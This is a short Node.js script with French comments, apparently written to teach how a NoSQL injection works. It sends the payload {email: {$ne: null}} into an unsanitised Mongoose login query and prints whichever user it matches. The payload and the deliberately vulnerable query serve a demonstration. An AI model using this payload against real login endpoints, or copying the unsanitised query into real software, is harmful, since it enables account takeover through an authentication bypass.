// DÉMONSTRATION UNIQUEMENT : montre l'effet d'une injection NoSQL (ne jamais faire ça en production).
require('dotenv').config();
const mongoose = require('mongoose');
const User = require('../models/User');

async function demo() {
  await mongoose.connect(process.env.MONGO_URI);

  // Charge envoyée par un attaquant à POST /auth/login.
  const payload = { email: { $ne: null }, password: 'x' };

  // Code vulnérable : on passe req.body.email tel quel à la requête.
  const user = await User.findOne({ email: payload.email });

  console.log('Requête exécutée : User.findOne({ email: { $ne: null } })');
  console.log('Utilisateur trouvé :', user ? `${user.email} (rôle ${user.role})` : 'aucun');
  console.log("=> La condition « email égal à » devient « email différent de null » : n'importe quel compte correspond.");
}

demo().finally(() => mongoose.disconnect());